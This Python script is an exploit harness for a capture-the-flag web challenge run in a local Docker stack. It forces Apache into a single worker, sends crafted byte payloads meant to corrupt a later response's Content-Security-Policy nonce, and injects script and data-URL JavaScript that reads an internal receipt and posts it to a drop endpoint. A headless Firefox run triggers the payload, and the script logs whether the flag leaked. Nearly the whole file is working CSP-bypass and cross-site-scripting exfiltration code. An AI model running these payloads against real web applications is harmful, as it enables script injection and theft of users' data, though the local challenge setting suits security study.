#!/usr/bin/env python3
from __future__ import annotations

import collections
import html
import http.client
import json
import os
import re
import shlex
import struct
import subprocess
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path


ROOT = Path(__file__).resolve().parent
CHAL_ROOT = ROOT.parents[2]
BASE = "http://127.0.0.1:28080"
CONTAINER = "xdd-codex08-local"
JSON_OUT = ROOT / "71_cross_request_worker_state_probe.json"
TEXT_OUT = ROOT / "71_cross_request_worker_state_probe.out"
LOCAL_RECEIPT = "NHNC{codex08_local_receipt_dom_clobber}"


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


OPENER = urllib.request.build_opener(NoRedirect)


def req(path_or_url: str, data: bytes | None = None, headers: dict[str, str] | None = None, timeout: int = 8) -> tuple[int, dict, bytes]:
    url = path_or_url if path_or_url.startswith("http") else BASE + path_or_url
    request = urllib.request.Request(url, data=data, headers=headers or {})
    try:
        with OPENER.open(request, timeout=timeout) as res:
            try:
                body = res.read(800_000)
            except http.client.IncompleteRead as exc:
                body = exc.partial or b""
            return res.status, dict(res.headers), body
    except urllib.error.HTTPError as exc:
        return exc.code, dict(exc.headers), exc.read(800_000)
    except Exception as exc:
        return 0, {"X-Codex-Error": type(exc).__name__ + ":" + str(exc)}, b""


def docker_exec(script: str, timeout: int = 30) -> subprocess.CompletedProcess[str]:
    return subprocess.run(
        ["docker", "exec", CONTAINER, "bash", "-lc", script],
        text=True,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        timeout=timeout,
    )


def start_stack() -> None:
    subprocess.run(["docker", "rm", "-f", CONTAINER], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    env = os.environ.copy()
    env["APP_PORT"] = "28080"
    env["REVIEW_PORT"] = "28081"
    p = subprocess.run(
        ["bash", str(ROOT / "02_build_run_local_stack.sh")],
        cwd=str(CHAL_ROOT),
        env=env,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        text=True,
        timeout=120,
    )
    if p.returncode != 0:
        raise RuntimeError(f"stack start failed\nstdout={p.stdout}\nstderr={p.stderr}")
    for _ in range(60):
        status, _headers, _body = req("/")
        if status == 200:
            return
        time.sleep(0.2)
    raise RuntimeError("local stack did not respond")


def stop_stack() -> None:
    subprocess.run(["docker", "rm", "-f", CONTAINER], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)


def tune_single_worker() -> dict:
    conf = r"""
cat >/etc/apache2/conf-enabled/zzz-codex71-single-worker.conf <<'EOF_CONF'
<IfModule mpm_prefork_module>
StartServers 1
MinSpareServers 1
MaxSpareServers 1
MaxRequestWorkers 1
MaxConnectionsPerChild 0
</IfModule>
EOF_CONF
apachectl -t
apachectl -k graceful || true
for i in $(seq 1 30); do
  if curl -fsS http://127.0.0.1:8080/ >/dev/null 2>&1; then
    echo "apache-ready-after=$i"
    break
  fi
  sleep 0.3
done
apachectl -M 2>/dev/null | grep -E 'mpm_|php' || true
pgrep -af 'apache2|apache2-foreground' || true
ps -eo pid=,ppid=,comm=,args= | awk '/\/usr\/sbin\/apache2 -DFOREGROUND/ && $0 !~ /awk/ {print}' || true
"""
    p = docker_exec(conf, timeout=20)
    return {"returncode": p.returncode, "stdout": p.stdout, "stderr": p.stderr}


def wait_for_app(seconds: float = 10.0) -> None:
    deadline = time.time() + seconds
    last = None
    while time.time() < deadline:
        status, headers, _body = req("/")
        last = (status, headers.get("X-Codex-Error"))
        if status == 200:
            return
        time.sleep(0.25)
    raise RuntimeError(f"app not ready after tuning: last={last}")


def apache_pids() -> list[str]:
    p = docker_exec(
        "ps -eo pid=,ppid=,comm=,args= | "
        "awk '/\\/usr\\/sbin\\/apache2 -DFOREGROUND/ && $0 !~ /awk/ {print $1\":\"$2\":\"$3}' || true",
        timeout=10,
    )
    return [line.strip() for line in p.stdout.splitlines() if line.strip()]


def create_note(name: bytes, memo: bytes = b"", slot: str = "codex71") -> str:
    body = b"&".join(
        [
            b"name=" + urllib.parse.quote_from_bytes(name).encode(),
            b"memo=" + urllib.parse.quote_from_bytes(memo).encode(),
            b"slot=" + urllib.parse.quote(slot).encode(),
        ]
    )
    status, headers, body_bytes = req(
        "/draft.php",
        body,
        {"Content-Type": "application/x-www-form-urlencoded"},
    )
    loc = headers.get("Location", "")
    if status != 303 or not re.search(r"id=[a-f0-9]{32}", loc):
        raise RuntimeError(f"draft failed status={status} loc={loc!r} body={body_bytes[:200]!r}")
    return loc


def nonce_from_csp(csp: str) -> str | None:
    m = re.search(r"script-src 'nonce-([^']*)'", csp)
    return m.group(1) if m else None


def read_drop(slot: str) -> str:
    status, _headers, body = req("/drop.php?" + urllib.parse.urlencode({"slot": slot}))
    if status != 200:
        return f"HTTP {status}"
    text = body.decode("utf-8", "replace")
    m = re.search(r"<pre>(.*?)</pre>", text, re.S | re.I)
    return html.unescape(m.group(1)) if m else ""


def run_firefox_internal(internal_path: str, timeout: int = 8) -> dict:
    url = "http://127.0.0.1:8080" + internal_path
    cmd = f"""
set -euo pipefail
profile="$(mktemp -d /tmp/codex71.XXXXXX)"
timeout {timeout}s firefox-esr --headless --new-instance --no-remote --profile "$profile" \
  --screenshot /tmp/codex71.png {shlex.quote(url)} \
  >/tmp/codex71.out 2>/tmp/codex71.err || true
sleep 0.3
printf '--- stdout ---\n'
cat /tmp/codex71.out 2>/dev/null || true
printf '\n--- stderr ---\n'
cat /tmp/codex71.err 2>/dev/null || true
rm -rf "$profile"
"""
    p = docker_exec(cmd, timeout=timeout + 6)
    return {"returncode": p.returncode, "stdout_tail": p.stdout[-1200:], "stderr_tail": p.stderr[-1200:]}


def raw_carry_name() -> bytes:
    return b"''''" + struct.pack("<H", 0x1800)


def script_probe_markup(slot: str) -> str:
    quoted_slot = urllib.parse.quote(slot)
    js = (
        "fetch('http://127.0.0.1:9100/archive/receipt')"
        ".then(r=>r.text())"
        f".then(t=>fetch('/drop.php?slot={quoted_slot}',{{method:'POST',body:t}}))"
    )
    data_url = "data:text/javascript," + urllib.parse.quote(js, safe=":/?&=,(){}.';+-")
    return (
        f'<script nonce="A">{js}</script>'
        f'<script src="{html.escape(data_url, quote=True)}"></script>'
    )


def poison_cases() -> list[tuple[str, bytes, str]]:
    directive = b"A; script-src-elem data:; x"
    return [
        ("known_raw_overread_empty", raw_carry_name(), "POISON71A"),
        ("known_raw_overread_directive_carry", raw_carry_name(), "A; script-src-elem data:; x"),
        ("q04_len17ff", b"''''" + struct.pack("<H", 0x17FF), "POISON71B"),
        ("q04_len1801", b"''''" + struct.pack("<H", 0x1801), "POISON71C"),
        ("q04_len2000", b"''''" + struct.pack("<H", 0x2000), "POISON71D"),
        ("q05_len1800", b"'''''" + struct.pack("<H", 0x1800), "POISON71E"),
        ("q06_len1800", b"''''''" + struct.pack("<H", 0x1800), "POISON71F"),
        ("q04_directive_tail", b"''''" + directive, "POISON71G"),
        ("q12_directive_tail", b"'" * 12 + directive, "POISON71H"),
        ("len1_struct_tail", b"''''" + struct.pack("<Q", 1) + b"A\0" + b"B" * 6, "POISON71I"),
        ("all_quotes_24", b"'" * 24, "POISON71J"),
        ("all_quotes_48", b"'" * 48, "POISON71K"),
    ]


def fetch_view(loc: str, carry: str, timeout: int = 8) -> dict:
    url = loc + "&" + urllib.parse.urlencode({"carry": carry})
    status, headers, body = req(url, timeout=timeout)
    csp = headers.get("Content-Security-Policy", "")
    nonce = nonce_from_csp(csp)
    return {
        "url": url,
        "status": status,
        "body_len": len(body),
        "error": headers.get("X-Codex-Error"),
        "csp": csp,
        "nonce": nonce,
        "normal_nonce": bool(nonce and re.fullmatch(r"[0-9a-f]{32}", nonce)),
        "has_target_directive": "script-src-elem data:" in csp,
        "body_has_poison": b"POISON71" in body or b"script-src-elem" in body,
    }


def main() -> int:
    start_stack()
    try:
        tuning = tune_single_worker()
        wait_for_app()
        baseline_loc = create_note(raw_carry_name(), b"", "codex71-baseline")
        baseline_slot = "codex71_baseline"
        baseline_probe = fetch_view(baseline_loc, script_probe_markup(baseline_slot))
        baseline_ff = run_firefox_internal(baseline_probe["url"].split(BASE, 1)[-1])
        baseline_drop = read_drop(baseline_slot)

        results = []
        for idx, (label, name, carry_text) in enumerate(poison_cases()):
            poison_loc = create_note(name, b"", f"codex71-poison-{idx}")
            probe_slot = f"codex71_{idx}_{re.sub('[^a-zA-Z0-9_]', '_', label)}"
            before = read_drop(probe_slot)
            pids_before = apache_pids()
            poison = fetch_view(poison_loc, carry_text, timeout=5)
            pids_after_poison = apache_pids()
            probe_loc = create_note(raw_carry_name(), b"", f"codex71-probe-{idx}")
            probe = fetch_view(probe_loc, script_probe_markup(probe_slot), timeout=5)
            ff = run_firefox_internal(probe["url"].split(BASE, 1)[-1], timeout=8)
            time.sleep(0.4)
            after = read_drop(probe_slot)
            pids_after_probe = apache_pids()
            results.append(
                {
                    "label": label,
                    "poison_name_hex": name.hex(),
                    "poison_carry": carry_text,
                    "drop_before": before,
                    "drop_after": after,
                    "drop_hit": bool(after),
                    "local_receipt_exfil": LOCAL_RECEIPT in after,
                    "pids_before": pids_before,
                    "pids_after_poison": pids_after_poison,
                    "pids_after_probe": pids_after_probe,
                    "apache_child_changed_after_poison": pids_before != pids_after_poison,
                    "poison": poison,
                    "probe": probe,
                    "firefox": ff,
                }
            )

        interesting = [
            r
            for r in results
            if r["drop_hit"]
            or not r["probe"]["normal_nonce"]
            or r["probe"]["has_target_directive"]
            or r["poison"]["status"] != 200
            or r["poison"].get("error")
        ]
        summary = {
            "base": BASE,
            "tuning": tuning,
            "baseline": {
                "probe": baseline_probe,
                "firefox": baseline_ff,
                "drop": baseline_drop,
            },
            "case_count": len(results),
            "status_counts": dict(collections.Counter(str(r["poison"]["status"]) for r in results)),
            "drop_hit_count": sum(1 for r in results if r["drop_hit"]),
            "receipt_hit_count": sum(1 for r in results if r["local_receipt_exfil"]),
            "interesting_count": len(interesting),
            "interesting": interesting,
            "results": results,
        }
    finally:
        stop_stack()

    JSON_OUT.write_text(json.dumps(summary, indent=2, sort_keys=True))
    lines = [
        "# cross-request worker-state probe",
        f"base={BASE}",
        f"case_count={summary['case_count']} status_counts={summary['status_counts']} "
        f"drop_hit_count={summary['drop_hit_count']} receipt_hit_count={summary['receipt_hit_count']} "
        f"interesting_count={summary['interesting_count']}",
        f"baseline_nonce={summary['baseline']['probe'].get('nonce')!r} baseline_drop={summary['baseline']['drop']!r}",
        "tuning_rc=" + str(summary["tuning"].get("returncode")),
    ]
    for r in summary["results"]:
        lines.append(
            f"{r['label']}: poison_status={r['poison'].get('status')} poison_err={r['poison'].get('error')} "
            f"probe_nonce={r['probe'].get('nonce')!r} target={r['probe'].get('has_target_directive')} "
            f"drop_hit={r['drop_hit']} receipt={r['local_receipt_exfil']} "
            f"child_changed={r['apache_child_changed_after_poison']}"
        )
    TEXT_OUT.write_text("\n".join(lines) + "\n")
    print(TEXT_OUT.read_text())
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
